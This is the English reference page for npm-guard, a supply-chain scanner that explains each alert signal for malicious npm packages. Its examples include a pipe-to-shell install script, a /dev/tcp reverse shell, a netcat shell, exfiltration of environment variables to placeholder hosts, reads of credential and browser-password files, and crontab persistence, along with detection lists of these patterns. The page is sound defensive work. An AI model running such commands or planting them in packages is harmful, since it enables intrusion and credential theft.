# What each alert means

🇧🇷 [Versão em português](ALERTAS.md)

Each signal adds points, up to 100. **LOW** goes up to 24, **MEDIUM** from 25 to 49 and **HIGH** from 50. This page explains each signal: what triggers it, an example, when it is usually legitimate and what to do.

The code examples are illustrative and inert: they show the pattern the analyzer looks for, not real attack code.

**First things first:**
- **An alert asks for review; it does not prove the package is malicious.** Build tools, CLIs and native libraries do things that look like an attack.
- **Change matters most.** In a PR, or whenever there is a previous version to compare with, npm-guard only scores what is **new**. An `esbuild` that has always spawned processes does not alert on every update; a date-formatting package that starts spawning does.
- **Time live counts.** For a new dependency on an established package, at a version published more than 30 days ago, `child_process`, `network`, `eval`, `code-load`, `sensitive-path`, `env-exfil`, `decode-spawn`, `too-deep` and the `new-…` signals for processes, network and sensitive files count half. The report says so when it happens.
- **To review**, look at the code at `https://www.npmjs.com/package/<name>?activeTab=code` and compare versions. The file and line of each finding are in the terminal output and in `--json`.
- **After reviewing**, approve with `npm-guard allow package@version` and commit `.npm-guard.json`. The approval only covers that version.

**Contents:**
[Known malware](#known-malware) ·
[Integrity](#integrity) ·
[Publishing](#publishing) ·
[Metadata](#metadata) ·
[Install scripts](#install-scripts) ·
[Running code](#running-code) ·
[Data theft](#data-theft) ·
[Self-spreading malware](#self-spreading-malware) ·
[Hidden code](#hidden-code) ·
[New behavior](#new-behavior) ·
[Outside the registry](#outside-the-registry)

---

## Known malware

### `known-malware`
**100 points.** The version is in the OpenSSF malicious packages database, queried through the [OSV](https://osv.dev) API (`MAL-…` advisories). The database gathers what npm, GitHub and security companies have already confirmed. The allowlist does not silence it and `baseline` does not accept it.

- **Why:** it catches what code analysis does not, including a package found to be malicious **after** it entered the lockfile: the lookup sends every dependency, not only the ones the PR changed, and one that was already in the lockfile shows up as "already in the lockfile".
- **Legitimate when:** practically never. A false positive in the database is rare and gets fixed there.
- **What to do:** do not install it. Remove the dependency or change the version; if it was already installed on a machine or in CI, treat it as an incident (rotate the tokens and keys that were reachable).
- **Privacy:** the lookup sends `api.osv.dev` the name and version of the npm registry dependencies; mirror ones, which may be private, are not sent. Turn it off with `osv: false` in the Action or `--no-osv` in the terminal.

## Integrity

Signs that what is about to be installed is **not** what was published. The allowlist silences none of them.

### `integrity-mismatch`
**50 points.** The hash of the downloaded tarball does not match what the registry says it published.

- **Example:** a registry proxy or mirror serves a different file from the original.
- **Legitimate when:** practically never. It may be an outdated corporate mirror.
- **What to do:** do not install. Check the network, the registry configured in `.npmrc` and any proxy in the way.

### `lock-mismatch`
**50 points.** The hash (`integrity`) recorded in the lockfile differs from the one published in the registry for that version.

- **Example:** a PR replaces the `integrity` of `lodash@4.17.21` in `package-lock.json` with the hash of another tarball, adds a second hash next to the right one (npm accepts either) or adds another, nested copy of the same version with a different tarball.
- **Legitimate when:** almost never. It may show up if the package was unpublished and republished. With a mirror (Artifactory, Nexus…), it also shows up when a **private** package has the same name and version as a public npm package: check that nobody registered the name on npm to trick the installer (_dependency confusion_).
- **What to do:** delete that part of the lockfile and regenerate it (`npm install`). In someone else's PR, be suspicious.

### `lock-url-mismatch`
**50 points.** The lockfile downloads a tarball (`resolved`) different from the one published for that version.

- **Example:** `"resolved": "https://registry.npmjs.org/other-package/-/other-package-1.0.0.tgz"` in the `lodash` entry. npm-guard would analyze the real `lodash`, but npm would install the other one.
- **Legitimate when:** almost never. A registry mirror URL (Artifactory, Nexus…) is accepted when the lockfile has the sha512 hash and the path is the published tarball's.
- **What to do:** same as `lock-mismatch`.

---

## Publishing

Signs of **how** the version was published. Stolen accounts usually publish from the attacker's machine, not from CI.

### `provenance-lost`
**30 points.** Earlier versions had the _provenance_ badge (published by CI, with an attestation) and this one does not.

- **Example:** `1.14.0` was published by GitHub Actions with provenance and `1.14.1` by hand. That is what happened in the 2026 `axios` attack.
- **Legitimate when:** the maintainer published from their own machine for some reason (broken CI, urgent release).
- **What to do:** check the project's repository for a matching tag and release, and whether the changelog agrees. If there is none, be suspicious.

### `new-publisher`
**15 points.** Published by an account that had never published this package.

- **Example:** `event-stream@3.3.5` was published by a new maintainer, who added the malicious dependency.
- **Legitimate when:** the project gained a new maintainer or changed the publishing account.
- **What to do:** check the repository to see whether that person is part of the project.
- **Being a long-time maintainer does not clear the account:** the alert shows up even if it was already on the maintainer list, as with `typescript@7.0.2`, published by a maintainer account that had never published it. We measured that discount and dropped it: in 39 of the 52 attacks in Datadog's dataset with this signal, the account used had been a maintainer for at least 14 days.

---

### `recent-release`
**20 points.** The version was published less than 72 hours ago.

- **Why:** almost every malicious version is found and removed from npm within hours or a few days (chalk/debug and nx in 2025 stayed up for a few hours). On its own it stays LOW; added to another signal (install script, publishing without provenance), it raises the level.
- **Legitimate when:** almost always: every new version goes through this. Dependabot opens PRs right after a release.
- **What to do:** if there are other signals, wait a day or two before merging. `baseline` does not accept recently published versions.

### `release-quarantine`
**50 points.** With the quarantine on (`min-age` in the Action, `--min-age` in the terminal), the version was published fewer days ago than configured.

- **Why:** the same idea as `recent-release`, but as a rule: no version gets in before npm and the community have time to catch an attack.
- **Legitimate when:** almost always; it is a wait, not an accusation.
- **What to do:** wait for the period to pass and re-run the job, or, if the update is urgent (a security fix, for example), review it and approve with `npm-guard allow`.

## Metadata

Weak on their own; they add up with other signals.

### `new-package`
**15 points.** The package was created less than 30 days ago.

- **Legitimate when:** almost always. New packages appear every day.
- **What to do:** together with other signals, look more closely.

### `typosquat`
**30 points.** The name is very close to a popular package (`expresss`, `reqeusts`, `lodahs`).

- **Legitimate when:** forks and adapters with similar names. Old or heavily downloaded packages do not get this signal.
- **What to do:** make sure you meant this package and not the popular one. `baseline` never accepts this signal.

### `removed-package`
**25 points.** npm removed the original package and published an empty placeholder in its place (`0.0.1-security`, "security holding package"). That is what it does with malicious packages.

- **Example:** `lodahs` and `crossenv`, which imitated `lodash` and `cross-env`.
- **Legitimate when:** the placeholder itself is harmless, but it is almost never what you meant to install. Names npm merely reserves and those of Node modules (`fs`, `http`) do not get this signal.
- **What to do:** check the name and switch to the right package. If an earlier version of this package was ever installed, treat it as an incident. `baseline` never accepts this signal.

### `low-downloads`
**10 points.** Fewer than 500 downloads a week.

### `no-repo`
**10 points.** `package.json` declares no repository: there is nowhere to check the source code.

### `url-dependency`
**40 points.** The package installs a dependency from a website instead of npm: `"ui-styles-pkg": "http://…"`. The package manager downloads whatever is there and may run its install scripts. npm never sees that code, and whoever controls the site can change it at any time.

- **Example:** the PhantomRaven campaign (2025 and 2026) published hundreds of nearly empty packages that only carried the attack this way.
- **Legitimate when:** rarely. None of the 2,500 most downloaded packages does this; the best-known case is `xlsx`, which its author distributes from `cdn.sheetjs.com`.
- **What to do:** check who owns the site. On an update, it only counts if the site is new compared to the previous version.

### `git-dependency`
**15 points.** The same, but straight from a GitHub, GitLab or Bitbucket repository (`"lib": "owner/repo"`).

- **Legitimate when:** the author uses their own fork with a fix that is not on npm yet.
- **What to do:** open the repository and check the owner. npm-guard does not analyze the code there.

### `git-optional`
**25 points.** The dependency that comes from git is in `optionalDependencies`. If it fails, the install goes on without a warning. Adds to `git-dependency`.

- **Example:** the May 2026 worm (TanStack, `@antv`) added `"@antv/setup": "github:antvis/G2#<commit>"`, and its code ran while that dependency was installed.
- **Legitimate when:** almost never: none of the 3,000 most downloaded npm packages has one.
- **What to do:** open the commit it points to on GitHub and look at the scripts in its `package.json`.

### `deprecated`
**5 points.** The maintainer marked the version as _deprecated_.

---

## Install scripts

`preinstall`, `install` and `postinstall` run on their own during `npm install`, before anyone reviews anything. That is where most attacks run.

### `install-script`
**25 points.** The package has an install script (or it changed since the previous version).

- **Example:** `"postinstall": "node setup.js"`.
- **Legitimate when:** native packages that compile or download binaries (`esbuild`, `sharp`, `bcrypt`), `husky`, `core-js`.
- **What to do:** read the script. In an update, a **new** script in a package that never had one is the most classic sign of a stolen account.

### `new-install-script`
**30 points.** On an update: the new version has an install script and the previous one had none. It adds to `install-script`, so it comes out as HIGH.

- **Example:** the attacks on Toptal and `is` (2025) and on `vant` (2024) and several Shai-Hulud versions only added a `preinstall`/`postinstall` to packages that never had one.
- **Legitimate when:** a native package starts compiling or downloading a binary (it happened about 7 times in 3 years across the 1,500 most downloaded packages, such as `@tailwindcss/oxide` and `@parcel/watcher`).
- **What to do:** read the script and the changelog. If the change is not announced, treat it as a stolen account.

### `install-script-dangerous`
**20 points.** The install script downloads or runs commands or packages: `curl`, `wget`, `| sh`, `powershell`, `npx`, `npm install`, `crontab`, `npm publish`, `trufflehog`, `git clone`, `pip install`, `certutil`, `deno run https://…`, or code written on the line (`python -c`, `perl -e`, a `node -e` that runs or downloads something). The package's other scripts it calls (`npm run setup`) count too.

- **Example:** `"postinstall": "curl https://example.invalid/p | sh"`.
- **Legitimate when:** rarely. Some tools download binaries this way.
- **What to do:** do not install without understanding what is downloaded. `baseline` never accepts this signal.

### `install-inline-exec`
**20 points.** The install script is a program written inline (`node -e "…"`) that runs commands. Adds to `install-script-dangerous`.

- **Example:** `node -e "require('child_process').execSync('npx …')"`, from 2026 packages that imitated tools from other languages.
- **Legitimate when:** almost never. A `node -e "try{require('./postinstall')}catch(e){}"` (core-js) only runs a file and does not count.
- **What to do:** read the whole script in `package.json`: the alert only shows an excerpt.

### `install-silenced`
**10 points.** The install script hides everything it would print (`> /dev/null 2>&1`).

- **Example:** `"<!(node index.js > /dev/null 2>&1 && echo stub.c)"` in `binding.gyp`, from the June 2026 worm.
- **Legitimate when:** an installer that wants to keep the screen clean. Hiding only the errors (`2>/dev/null`) is the common form and does not count.
- **What to do:** look at what the file it runs does.

### `bin-shadow`
**30 points.** The package installs an executable (`bin`) named after a system command: `node`, `npm`, `git`, `curl`, `python`… npm puts dependencies' `bin` files first in the project's scripts, so an `npm run build` that calls `node` would run the package's one.

- **Example:** `"bin": { "node": "./x.js" }` in a formatting library. It needs no install script to run.
- **Legitimate when:** only in the programs themselves (`npm`, `yarn`, `pnpm`, `node`), which do not alert. Among the 5,000 most downloaded packages, no other does this.
- **What to do:** do not install without understanding why. `baseline` never accepts this signal.

### `install-file-dangerous`
**30 points.** The file the install script runs downloads, decodes or runs commands.

- **Example:** `"postinstall": "sh install.sh"`, and `install.sh` runs `curl … | sh`. In a `setup.js`, what counts is a `curl … | sh` written in a string of the file or of what it imports; the rest shows up in the other signals (`network`, `child_process`…).
- **In an update:** it counts again if the file's content changed.
- **Legitimate when:** rarely. Some tools download a binary through a shell script.
- **What to do:** open the file and see what it downloads and from where. `baseline` never accepts this signal.

### `opaque-install-file`
**25 points.** The install script runs a file that cannot be read: binary, encrypted, too large or nested too deeply. In an update, it counts again if the file's content changed.

- **Example:** `"postinstall": "node bundle.js"` with a 6 MB `bundle.js`, as in Shai-Hulud.
- **What to do:** be suspicious. Legitimate install code is usually short and readable. `baseline` never accepts this signal.

---

## Running code

### `child_process`
**20 points.** The package runs system commands: `child_process`, `process.binding("spawn_sync")`, `process.execve`, `Bun.spawn`/`` Bun.$`…` ``, `Deno.Command`, or a function of a system library (`node:ffi`, on by default in Node 26, `bun:ffi`, `koffi`).

- **Example:** `require("child_process").exec("...")`.
- **Legitimate when:** CLIs, build tools, `git`, compilers.
- **What to do:** in a library with no reason for it (formatting, utilities), look at the command it runs.

### `network`
**10 points.** The package uses the network: Node modules (`http`, `https`, `net`, `dns`…), `fetch`, `WebSocket` or libraries such as `axios`, `got` and `node-fetch`.

- **Legitimate when:** API clients, SDKs, servers.
- **What to do:** in a library that should not talk to the network, see where the request goes.

### `eval`
**15 points.** The package runs code built at runtime: `eval`, `new Function`, the function constructor reached without writing `Function`, `new Worker(code, { eval: true })`, `Runtime.evaluate` through `node:inspector`, or a `node` opened without a file that gets the code through standard input.

- **Example:** `eval(Buffer.from(payload, "base64").toString())`.
- **Legitimate when:** template engines (`lodash.template`, `ejs`), validators that generate code (`ajv`), bundlers.
- **What to do:** see where the executed text comes from. If it is an embedded, encoded string, that is an alarm.

### `code-load`
**10 points.** Compiles and runs code through other doors: `vm.runInThisContext`, `module._compile`, `new vm.Script`.

- **Legitimate when:** loaders such as `jiti`, `ts-node`, `@babel/register`, `pirates`.

### `decode-exec`
**20 points.** In the same file: decodes base64 (or decrypts) **and** runs the result (`eval`, or passed straight to `exec`/`spawn`).

- **Example:** `eval(atob("Y29uc29sZS5sb2coMSk="))`.
- **What to do:** this is the classic _dropper_ pattern. Decode the string and see what it holds.

### `drop-and-run`
**40 points.** The code decodes base64 (or encrypted) content, writes it to a file and loads or runs **that same file**.

- **Example:** `get-power` (2026) carried the malware in `parse.ts.map`, which looks like a source map. `index.js` decoded it to `parsetmp.js`, called `require` on it and deleted both. `crypto-reader-info` (2026) used a name drawn at random on each run, in the temporary folder.
- **Legitimate when:** rarely. Some tools embed a binary and extract it to run it.
- **What to do:** decode the content without running it and read what comes out. `baseline` never accepts this signal.

### `packed-code`
**40 points.** The file carries a whole program, compressed and in base64, decompresses it (`inflateSync`, `gunzipSync`…) and runs it (`module._compile`, `vm`, `eval`).

- **Example:** `scan-store` (2026): 180 thousand characters in a `lib/defaults.js` that claimed to be locale settings.
- **Legitimate when:** almost never. Embedding compressed WebAssembly is common and does not count, because it is not run as text. None of the 3,000 most downloaded npm packages triggers it.
- **What to do:** do not install it without knowing what is in there.

### `hidden-process`
**25 points.** The code starts a process detached from the program (`detached`), with no window (`windowsHide`) and no output, or a hidden PowerShell window (`-WindowStyle Hidden`). The process keeps running after the program ends, and nobody sees it.

- **Example:** `sort-btree` (2026), an imitation of `sorted-btree`, had this inside `BTree.set`: when the program stored key 100, the malware started, with no install script at all. `array-frames` and `native-runner` did the same when imported.
- **Legitimate when:** a command-line tool keeps a server in the background or sends telemetry without blocking the terminal (`playwright`, `@expo/cli`). In a math, date or color library there is no explanation for it. In an update, it only counts if the previous version did not run commands or if the new code is obfuscated.
- **What to do:** check which program is started and with which arguments. Together with obfuscated code, do not install it.

### `decrypt-drop`
**40 points.** The code decrypts content (`createDecipheriv`) with a key written in the code itself and saves the result to disk. A key in plain sight protects nothing: it only keeps whoever analyzes the package from seeing the content.

- **Example:** `imgbundle` (2026, MALFEX campaign) decrypted a `banner.jpg` that came from another package, saved the result and deleted the original.
- **Legitimate when:** rarely, such as tools that open a file format with a public, well-known key. Decrypting with a password received from outside does not count. None of the 3,000 most downloaded npm packages triggers it.
- **What to do:** find out what comes out of the decryption, without running it. `baseline` never accepts this signal.

### `disguised-binary`
**40 points.** A file named like data, text, an image or a font (`.dat`, `.png`, `.txt`, `.map`…) is actually an executable program for Linux, macOS or Windows. The alert shows which ones.

- **Example:** `hydration-dim-kit` and `kit-map-vim` (2026) carried a program in `dist/internal/calc.dat` and ran it on the first `import`, with comments about a "native accelerator".
- **Legitimate when:** practically never. Legitimate binaries use their own extension (`.node`, `.so`, `.exe`) or none, and those do not count.
- **What to do:** do not install it. npm-guard does not analyze what the program does; `baseline` never accepts this signal.

### `cover-tracks`
**20 points.** After decoding content, writing it to a file and running that file (`drop-and-run`), the code deletes it. Whoever investigates finds only a normal-looking `index.js`. Adds to `drop-and-run`.

- **Example:** `get-power` (2026) deleted `parsetmp.js` right after the `require`.
- **Legitimate when:** a tool cleaning up its own temporary file. Rare together with decoded content.
- **What to do:** if the package was already installed, the file is no longer on disk: look at the published tarball (`npm pack <package>`).

### `eval-require`
**25 points.** Runs text as code and hands it `require`: `new Function("require", code)(require)`, also written `new (Function.constructor)(…)`. With `require`, that text can read files, use the network and run commands. Adds to `eval`.

- **Example:** `express-session-handler`, `hardhat-core` and other 2026 packages that imitate well-known libraries: they fetch a JSON and run one of its fields this way.
- **Legitimate when:** in tools that load modules on their own (bundlers, test environments).
- **What to do:** see where the text comes from. If it comes from the network, it is remote code execution.

### `global-require`
**40 points.** Stores `require` (or `module`) in the global scope under another name: `global['r'] = require`. Code run from text cannot see the file's `require`; this way it can, and it may read files, use the network and run commands.

- **Example:** `tailwindcss-merge`, `sass-formats` and `typeorm-encrypt` (2026), copies of well-known libraries with an obfuscated file that starts like this.
- **Legitimate when:** rare. None of the 2,279 popular packages we measured does it. `global.require = require`, with the usual name, does not count.
- **What to do:** look at what comes right after. If it is one huge unreadable line, do not install.

### `silent-install`
**30 points.** The code runs `npm install <another package>` with its output hidden (`--silent`, `--loglevel silent`…). The installed package shows up neither in the dependencies nor in the lockfile, so nobody reviews it.

- **Example:** `multer-express` and `rbac-auth` (2026): when loaded, they silently install the package that carries the malware.
- **Legitimate when:** tools that install an add-on at your request, but they usually tell you. `esbuild` and `swc` install their own version, show errors and do not trigger it.
- **What to do:** analyze the installed package too: `npx @lucasschiavo95/npm-guard check <package>`.

### `reverse-shell`
**50 points.** Opens a reverse shell: wires a terminal on the machine to a network connection, so whoever is on the other end can type commands into it. Applies to code and to the install script.

- **Example:** `bash -i >& /dev/tcp/<ip>/9999 0>&1`, `nc -e /bin/sh …`, or a `spawn("/bin/sh")` wired to a `net.connect`.
- **Legitimate when:** security and penetration-testing tools that carry these commands in a list.
- **What to do:** do not install it. If you already did, treat the machine as compromised: disconnect it from the network and change passwords and tokens from another one.

### `disguised-require`
**30 points.** Loads another package while hiding its name (`import(["http","-","x"].join(""))`) or the `require` itself (`module['require']("x")`), so the dependency does not show up in a search.

- **Example:** `discord-mfa-solver` (2026): the malicious code was in the package loaded this way.
- **Legitimate when:** tools that dodge the bundler on purpose. Node's own modules (`["f","s"].join("")`), paths and per-platform names (`"@x/core-" + process.platform`) do not count.
- **What to do:** analyze the loaded package too: `npx @lucasschiavo95/npm-guard check <package>`.

### `decode-spawn`
**10 points.** Decodes base64 and uses `child_process` in the same file, without one going straight into the other.

- **Legitimate when:** common in large tools (`typescript`, `esbuild`), which is why it scores low.

---

## Data theft

### `machine-id`
**25 points.** In the same file, and close to each other, it reads the user name (`os.userInfo()`, `whoami`) and the machine name (`os.hostname()`), and uses the network. It tells the attacker which computer they got into, before deciding what to do with it.

- **Example:** `quartz-core` (2026) sent both in a DNS query during the install. It is also what _dependency confusion_ tests do (a public package named like an internal one).
- **Legitimate when:** rarely. None of the 3,000 popular packages measured does it.
- **What to do:** see where it goes. If the package is named like an internal package of your company, tell the security team.

### `env-exfil`
**25 points.** In the same file: reads all of `process.env`, or variables with secret-looking names (`*_TOKEN`, `*_KEY`, `NPM_*`, `AWS_*`, `GITHUB*`), **and** uses the network.

- **Example:** `https.request({ host: "collector.invalid" }).end(JSON.stringify(process.env))`.
- **Legitimate when:** SDKs that read their own key (`process.env.STRIPE_KEY`) and call their own API. Reading a variable chosen at runtime (`process.env[name]`, as axios does with `HTTP_PROXY`) only counts if the file also names a secret, such as `"NPM_TOKEN"`. The same goes for a constant that holds `process.env` only to read variables (`const env = process.env; return env[name]`, in axios 1.22); copying, serializing, iterating or passing that constant on still counts as the whole object.
- **What to do:** see which variables are read and where they go. Sending the whole environment out is never legitimate.

### `exfil-endpoint`
**40 points.** The code, or the install script, references a service that only exists to receive data: Burp Collaborator and `oastify.com`, interactsh and `oast.*`, `webhook.site`, `requestbin`, `pipedream.net`, `canarytokens`, `dnslog.cn`, `ceye.io` a Discord webhook with an id or a Telegram bot with its token written in the code.

- **Example:** `https.get("https://" + os.hostname() + ".x1y2.oastify.com")`, the pattern of hundreds of *dependency confusion* packages.
- **Legitimate when:** almost never: none of the 3,000 legitimate packages tested references these services. Security testing tools may.
- **What to do:** do not install it. Check what is sent; it is usually the machine name, user, folder and sometimes environment variables.

### `sensitive-path`
**25 points.** The code refers to credential files: `~/.ssh`, `id_rsa`, `~/.npmrc`, `~/.aws`, `~/.kube`, `~/.gnupg`, `.git-credentials`, `.bash_history`.

- **Example:** `fs.readFileSync(os.homedir() + "/.npmrc")`.
- **Legitimate when:** deploy tools, SSH and cloud clients, npm itself.
- **What to do:** together with `network`, this is the token-theft pattern (nx s1ngularity, Shai-Hulud).

### `browser-credentials`
**30 points.** The code refers to where the browser stores passwords, cookies and cards, or to the key that decrypts them:
- **Chrome, Edge, Brave, Opera and Vivaldi:** `Login Data`, `Web Data`, `Cookies`, `Local State`;
- **Firefox:** `logins.json`, `key4.db`, `cookies.sqlite`;
- **Safari:** `Cookies.binarycookies`;
- **The decryption key:** the macOS Keychain ("Chrome Safe Storage", `security find-generic-password`), Windows DPAPI and Linux `secret-tool`.

- **Example:** `fs.copyFileSync(path.join(profile, "Login Data"), tmp)`.
- **Legitimate when:** rarely. Tools that import browser cookies (`chrome-cookies-secure`). Opening the browser with a profile (puppeteer, playwright) does not trigger it.
- **What to do:** in a library that is not about browsers, treat it as credential theft.

### `wallet-path`
**30 points.** The code refers to cryptocurrency wallet data:
- **Browser extensions:** MetaMask, Phantom, Coinbase Wallet, Trust, Binance, TronLink, Ronin, Rabby;
- **Desktop wallets:** Exodus, Electrum, Atomic, Ethereum keystore, `solana/id.json`.

- **Example:** `fs.readdirSync(profile + "/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn")`.
- **Legitimate when:** almost never outside wallet tools. A link to the extension store does not trigger it.
- **What to do:** treat it as a wallet stealer, common in "fake job interview" campaigns.

### `clipboard-hijack`
**35 points.** In the same file: reads the clipboard (`navigator.clipboard.readText`, `pbpaste`, `xclip -o`, `Get-Clipboard`, `clipboardy`) **and** has a hardcoded wallet address.

- **Example:** reads what was copied and, if it looks like an Ethereum address, replaces it with the attacker's.
- **What to do:** treat it as malware. There is no legitimate reason for a library to do both.

### `wallet-addresses`
**25 points.** The same file has hardcoded addresses for more than one cryptocurrency (BTC, ETH, TRON, LTC, DOGE). Base58 addresses only count with a valid checksum.

- **Example:** the code injected into `chalk` and `debug` in 2025 had lists of addresses for several networks to swap payment destinations.
- **Legitimate when:** rarely. Web3 libraries, with contract addresses for a single network, do not trigger it.

### `persistence`
**25 points.** The code touches system startup, to run again later:
- **Schedulers:** `crontab`, `schtasks /create`, `launchctl load`, `systemctl enable`;
- **Startup folders:** LaunchAgents, systemd, autostart, the Windows Startup folder;
- **Windows registry:** the `CurrentVersion\Run` key;
- **Direct command:** `spawn("crontab", …)`, `execFile("schtasks", …)`.

- **Example:** `exec("(crontab -l; echo '@reboot node ~/.x.js') | crontab -")`.
- **Legitimate when:** app auto-start tools (`auto-launch`). The bare word `crontab`, as a parameter name (`@sentry/node` monitors scheduled jobs), does not trigger it.
- **`.bashrc`, `.zshrc` and `.profile`:** they do not score on their own, because CLIs write shell _completion_ there (`nx`, `cf`). They only count when a new version starts touching them (`new-shell-rc`).
- **Git hooks:** `git config --global core.hooksPath` (or `init.templateDir`) applies to every repository on the machine and counts. The project's own, as `husky` does, do not.
- **What to do:** see what gets written. An ordinary library has no reason to schedule itself.

---

### `agent-hook`
**30 points.** The code plants a trigger in an editor or AI assistant: a command that runs by itself when someone opens the project or starts a conversation.
- **VS Code:** `.vscode/tasks.json` with `"runOn": "folderOpen"`;
- **Claude Code, Cursor, Gemini CLI and Codex:** the `hooks` in their settings, such as `SessionStart`.

- **Example:** the 2026 worm that hit TanStack and SAP wrote `.claude/settings.json` and `.vscode/tasks.json` into the victim's projects. Removing the package does not remove the trigger, and it goes along in the next commit.
- **Legitimate when:** tools that install themselves into Claude Code or Cursor at your request. Only reading these settings does not count, and of the 3,000 most downloaded npm packages only Claude's own SDK triggers it.
- **What to do:** if you already installed it, look for `folderOpen` and `hooks` in these files, in the project and in your home folder, before opening the editor again.

---

## Self-spreading malware

The **Shai-Hulud** pattern (2025): with the npm token of whoever installed it, the malware lists that person's packages, injects a `postinstall` into each one and republishes them.

### `worm-publish`
**50 points (HIGH on its own).** In the same file:
- **publishes to npm:** `npm publish`, `pnpm publish`, `yarn npm publish`, or `spawn`/`execa` of the package manager with `publish`;
- **and** looks up a maintainer's packages (`/-/v1/search?text=maintainer:`) or rewrites a `package.json` install script (`pkg.scripts.postinstall = ...`).

- **Legitimate when:** no known case. Release tools (semantic-release, release-it, lerna, changesets) publish but do neither of the two.
- **What to do:** treat it as malware. If it ran, rotate your npm token and check whether your packages got versions you did not publish.

### `github-backdoor`
**40 points.** The code registers the machine as a GitHub Actions _runner_ (`/actions/runners/registration-token`, `config.sh --url`/`--token`), as in Shai-Hulud 2.0, or builds a workflow with `toJSON(secrets)`, which prints every repository secret.

- **Legitimate when:** runner management tools. API clients that only list the routes (`@octokit`) do not trigger it.
- **What to do:** if it ran, check **Settings → Actions → Runners** and the workflows in your repositories.

### `secret-scanner`
**25 points.** Uses TruffleHog or Gitleaks, tools that search the disk for secrets, **and** the network in the same file. Shai-Hulud downloaded TruffleHog to find tokens and sent them out.

- **Legitimate when:** tools that integrate Gitleaks without sending anything over the network (`dotenvx`) do not trigger it.

---

## Hidden code

### `obfuscation`
**25 points.** Traces of an obfuscator: identifiers in the `_0x4a3f` style, or the structure obfuscator.io leaves even with other names (the function that holds the string list and replaces itself, and the decoder's alphabet). Also functions rewritten by js-confuser (`function (...a) { a.length = 1; … }`).

- **Example:** `var _0x1a2b=["child_process","exec"];require(_0x1a2b[0])[_0x1a2b[1]](...)`.
- **Legitimate when:** rare in open-source packages. Some commercial products obfuscate their own code.
- **What to do:** in a new version of a package that was never obfuscated, it is an alarm (`chalk`/`debug`, 2025).

### `disguised-url`
**40 points.** An address written backwards (`//:sptth`), in rot13 (`uggcf://`), in base64 (`aHR0cHM6Ly…`), in hexadecimal or with `String.fromCharCode`, including when it is built from pieces.

- **Example:** `evm-validation` (2026), a one-line "validation library": it joined pieces of text, undid the rot13, reversed the result and fetched whatever was at that address.
- **Legitimate when:** practically never. The only reason is to keep the address out of a search for `https://`.
- **What to do:** undo the change and look at the domain. `baseline` never accepts this signal.

### `manifest-payload`
**40 points.** A text field of `package.json` (the description, for example) is a base64-encoded program. It is stored on the registry, and another program fetches it with `npm view <package> description | base64 -d | sh`.

- **Example:** a 2026 package whose description was a whole shell script.
- **Legitimate when:** we know of no case.
- **What to do:** do not install it, and look in your project for whatever fetches this package's description.

### `encoded-blob`
**10 points.** Long base64 or hex strings, or high-entropy strings. Only counts when there is no `obfuscation`.

- **Legitimate when:** common: data tables, fonts, WebAssembly and embedded images.

### `hidden-code`
**40 points.** A statement starts after 150 or more spaces on the same line: it is off screen in the editor and in the GitHub diff. Spaces inside a string do not count.

- **Example:** the attack on `@react-native-aria` and `@gluestack-ui` (2025) put the malicious code at the end of a legitimate line, after hundreds of spaces.
- **Legitimate when:** it was not seen in any of the 3,000 legitimate packages tested.
- **What to do:** open the file and scroll the line to the end.

### `invisible-code`
**40 points.** The file has a run of 16 or more characters no editor shows: Unicode variation selectors and "tags", zero-width characters, Hangul fillers. A string that looks empty (`""`) holds the whole code there, to be decoded and run.

- **Example:** GlassWorm and `os-info-checker-es6` (2025). An emoji has at most seven of these characters in a row.
- **Legitimate when:** practically never in a library.
- **What to do:** open the file in an editor that shows invisible characters (VS Code warns) and see what reads that string. `baseline` never accepts this signal.

### `too-deep`
**10 points.** The file is nested too deeply for AST analysis and was read as text only. What the text shows scores separately.

- **Legitimate when:** generated code with huge chains. It is also a way to hide code from the analyzer.

### `skipped-file`
**20 points.** A JS file too large for full analysis (over 5 MB). Up to 50 MB it is checked as text, with the same rules, and whatever shows up there scores normally; above that, it is not read. In an update, it only scores if the file is new or changed.

- **Legitimate when:** large bundles (`typescript`, `next`).
- **What to do:** if the file is new and the install script runs it, be suspicious.

---

## New behavior

### `new-child_process`, `new-network`, `new-sensitive-path`, `new-browser-credentials`, `new-wallet-path`, `new-persistence`, `new-shell-rc`, `new-npm-publish`, `new-obfuscation`, `new-agent-hook`
**30 points each.** The new version started doing something the previous one did not do in any file.

- **Example:** `widget@1.0.1` started using `network` and `sensitive-path`; `1.0.0` used neither.
- **`new-shell-rc`:** the new version started referring to `~/.bashrc`, `~/.zshrc` or `~/.profile`. That is where nx s1ngularity (2025) wrote a command that shut the machine down every time a terminal opened.
- **Legitimate when:** the new version gained a feature that explains it (an HTTP client switching to `undici`, a CLI adding telemetry).
- **What to do:** read the changelog and the diff between versions. This is the most useful signal in an update PR.

The diff is per package, not per file: a behavior the package already had in some file does not score again when it shows up in another. Running commands through a library (`execa`, `cross-spawn`, `shelljs`, `tinyexec`, `nano-spawn`, `zx`…) counts as already having `child_process`: `default-browser` 5.2 swapped `execa` for `node:child_process` and does not score `new-child_process` for it.

### `new-endpoint`
**40 points.** The new version started sending requests to a domain the previous one did not call. It counts an address written in the code itself and passed straight to a network call (`fetch`, `axios.post`, `https.request`, `got`, `new WebSocket`, `xhr.open`, `sendBeacon`), in a constant, or in the `src` of an image or script (`img.src = "https://…"`). A new subdomain of a domain that was already called does not count (`api.x.com` and `cdn.x.com` are the same `x.com`), nor do `localhost`, the local network and `example.com`.

- **Example:** `xrpl` 4.2.1 (2025) and `@solana/web3.js` 1.95.7 (2024), two wallet libraries that already used the network, gained a `fetch("https://0x9c.xyz/xc", { headers: { "ad-referral": seed } })` that sent the private key to a domain registered days before. It was the only change: without this signal both were LOW. With it, MEDIUM; counting the version's age (`recent-release`), HIGH.
- **Legitimate when:** the library started talking to a new service of its own project (`prisma` 7 calls `prisma-generate-server.prisma.workers.dev`) or moved to another domain. In the legitimate packages measured, it happened in 1 of 451 major updates and in none of 2,122 updates within the major.
- **What to do:** look at the domain in the reason and find the call in the diff. Be wary of a freshly registered domain unrelated to the project, and of what goes along in the request (key, seed, token, environment variables).
- **Does not catch:** an address built at run time or stored far from the call, and a domain the previous version already called.

### `new-bin-behavior`
**10 points.** The new version started using `child_process` or the network, but **only in the command-line executable** (`bin`) of a package that is also a library. It replaces the 30-point `new-child_process`/`new-network`.

- **Example:** `dotenv` 18 gained the `dotenv run -- <command>` command, which runs the command it is given. `child_process` is only in `dist/cli.cjs`; `dotenv/config`, which the project imports, runs nothing. With this signal the update is MEDIUM 30 instead of HIGH 50: it shows up in the comment, but does not fail `fail-on: alto` on its own.
